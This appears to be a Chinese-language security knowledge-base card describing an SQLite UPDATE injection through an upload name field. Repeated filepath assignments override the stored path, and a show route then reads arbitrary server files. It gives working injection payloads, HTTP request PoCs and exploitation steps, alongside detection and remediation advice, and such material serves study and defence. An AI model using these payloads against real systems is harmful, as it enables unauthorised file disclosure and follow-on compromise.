---
id: web-generic-sqli-update-duplicate-assignment-override-app-filepath-arbitrary-read
title: UPDATE 注入用重复列赋值覆盖应用自己写入的 filepath：追加 ,filepath='/绝对路径',username='x 绕开拼接后缀，SQLite 任意文件读取
type: scenario
domain: web
path: web/generic/sqli
technique: update-duplicate-field-assignment-override-app-value-file-read
tags:
- sqli
- sqlite
- update-injection
- duplicate-assignment
- arbitrary-file-read
- filename-injection
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-19'
updated: '2026-12-19'
verification:
  verified_by: V1390
  verified_at: '2026-12-19T18:03:51+08:00'
  notes: 已对照原文核对：UploadForm[name] 拼入 filepath 注释/update users set filepath='<filename>' where id=会话 id、单引号闭合追加重复 filepath 赋值、最后一个生效（原文：传入多个 filepath 最终生效为最后一个）、用 ,username='lilac 吞 .ext 后缀、show 路由 file_get_contents(filepath) 读 /etc/apt/sources.list 与 etc/apache2/sites-enabled/000-default.conf 得 DocumentRoot 均与原文一致；卡片标题/别名/正文不含比赛名与题目名、不含题目地址/文章ID/来源URL。原文无受影响版本，未设 affected_versions。dedup 复查：related 的堆叠注入 s_filedata 卡为堆叠查询改路径，同一 SQL 语义的 MySQL 子查询卡为子查询取数，本条为 SQLite 常量覆盖应用自身赋值以控制文件路径，触发/PoC 不同，dedup_review 理由成立，保留。
url: /docs/web/generic/sqli/web-generic-sqli-update-duplicate-assignment-override-app-filepath-arbitrary-read/
draft: false
kb_aliases:
- SQL 字段覆盖
- UPDATE 重复列赋值覆盖
- filepath 字段覆盖任意读
- 上传 filename 注入覆盖 UPDATE 赋值
- 补充 username 列吞掉后缀
---

# 一句话结论

上传接口把 `UploadForm[name]` 直接拼进 `update users set filepath = '<name>.<ext>' where id = <会话id>`，在 `name` 中闭合单引号并追加第二个 `filepath='<绝对路径>'` 及 `username='x` 列，SQLite 对同一列的重复赋值以后者为准，从而覆盖应用生成的 `../uploads/<name>.<ext>`，把用户 `filepath` 改成任意绝对路径；随后 `show` 路由 `file_get_contents($model->filepath)` 即可读任意文件（/etc/passwd、apache 站点配置、框架源码），并借配置泄漏 web 根路径。

# 原理

- **注入点**：应用拼出的文件路径为 `$filepath = '../uploads/'.$_POST['UploadForm[name]'].'.'.pathinfo($_FILES[...]['name'], PATHINFO_EXTENSION)`；上传成功后执行 `update users set filepath = '<$filename>' where id = <Yii 会话 id>`，`name` 未做单引号过滤。
- **为什么需要覆盖**：`name` 后面固定被拼上 `.<上传扩展名>`。只闭合引号会让路径多出后缀（`/etc/apt/source.<ext>`），必须把整个 `filepath` 的值改掉。
- **SQL 语义**：UPDATE 的 SET 列表允许同一列出现多次，按从左到右求值，后出现的赋值覆盖先前的值（SQLite、MySQL 均如此）。注入把语句变成：
  `update users set filepath = '../uploads/',filepath='/etc/apache2/sites-enabled/000-default.conf',username='lilac.<ext>' where id = <id>`
  其中 `username='lilac` 用来配合模板尾部自带的 `'` 闭合出合法字符串，把剩余的 `.<ext>` 吞进 username；最后一次 `filepath` 赋值生效，值为攻击者指定的绝对路径。
- **读取**：`actionShow` 从数据库按会话 id 取出用户记录后执行 `$content = @file_get_contents($model->filepath); echo $content;`，路径完全来自被覆盖的字段，于是成为任意文件读取（不需要回显注入，也不需要 UNION）。
- **为什么成立**：字符串拼接 SQL 使 UPDATE 注入成立；重复列赋值语义使「追加一次赋值」即可覆盖前面的值；filepath 被后续当作文件路径直接 `file_get_contents` 则是任意文件读的 sink。

# 触发条件

- 已登录普通用户（注册即可），上传接口的 `name`（或同类字段）被拼进 UPDATE 的 SET 字符串位置。
- 数据库为 SQLite（或任何重复列赋值后者生效的数据库）。
- 应用把该字段持久化后，在另一处把它当文件路径交给 `file_get_contents`/`readfile` 等文件函数。
- 上传动作会触发 UPDATE 执行（需上传一个合法扩展名文件以走完 `$model->upload()` 返回路径）。

# 利用步骤

1. 确认表结构（如 readme 给出的 `users(id, username, password, filepath)`）与上传后 `show` 路由从数据库取 filepath 读文件的逻辑。
2. 测试单引号报错/行为变化，确认 `UploadForm[name]` 被拼进 UPDATE 的 SET 字符串。
3. 先用「补全后缀」方式验证：`name = ',filepath='/etc/apt/source` + 上传文件名 `lilac.list` → 被拼 `.list` 恰好补全 `/etc/apt/sources.list`，`show` 读到该文件。
4. 改为「加列吞后缀」：`name = ',filepath='/etc/apache2/sites-enabled/000-default.conf',username='lilac` + 任意文件名 → 读到 Apache 站点配置，得到 DocumentRoot（web 绝对路径），进而按 Yii 脚手架结构读 `controllers/UsersController.php` 等源码。
5. 之后可把 `filepath` 改成任意绝对路径（后续关联卡用它设置 `Phar://...` 触发反序列化）。

# PoC

```text
POST /index.php?r=users/file  (multipart)
UploadForm[name]=',filepath='/etc/apache2/sites-enabled/000-default.conf',username='lilac
UploadForm[imageFile]=@whatever  (filename=whatever)

# 形成 SQL（示意）：
# update users set filepath = '../uploads/',filepath='/etc/apache2/sites-enabled/000-default.conf',username='lilac.whatever' where id = <id>
# 最后赋值的 filepath 生效

GET /index.php?r=users/show   -> 返回 000-default.conf 内容，含 DocumentRoot /var/www/html/xxx/web
```

```text
# 变体：只追加一个 filepath，用上传文件扩展名补全目标路径
UploadForm[name]=',filepath='/etc/apt/source
上传文件名 lilac.list  ->  filepath='/etc/apt/sources.list'
```

# 变体与关联

- 变体：目标路径没有合适扩展名时，追加 `,username='x`（或任意字符串列）把模板剩下的 `.<ext>'` 吞掉。
- 变体：若可注入位置是数值型或没有后续 `'`，可改用 `--`/`/*` 注释闭合；SQLite 注释用 `--`。
- 关联：[[web-generic-sqli-mysql-update-duplicate-assignment-subquery]]（同一 SQL 语义：SET 重复赋值后者生效，MySQL 下用子查询取数；本卡是 SQLite 下用常量覆盖应用自己的赋值以控制文件路径）、[[web-php-deserialization-phar-file-get-contents-db-path-case-bypass-guzzle-filecookiejar-webshell]]（把本字段覆盖为 Phar:// 路径后的二阶利用）。
- 边界：SQL 参数化/白名单字段名、数据库不允许重复列赋值、或读取处对路径做白名单时失效。

# 检测与防御

- 修复：UPDATE 用参数化查询或字段白名单；`name` 只允许安全文件名字符。
- 修复：读取 `filepath` 前做绝对路径白名单校验（限制在 uploads 目录内），禁止 `file_get_contents` 读取任意路径。
- 检测：请求参数中出现 `',filepath=`、`,username=` 等闭合 + 追加列模式；上传名含引号/逗号；单条 UPDATE 中对同一列重复赋值。
- 加固：数据库账号最小权限；uploads 目录外的读取一律拒绝；`open_basedir` 限制。
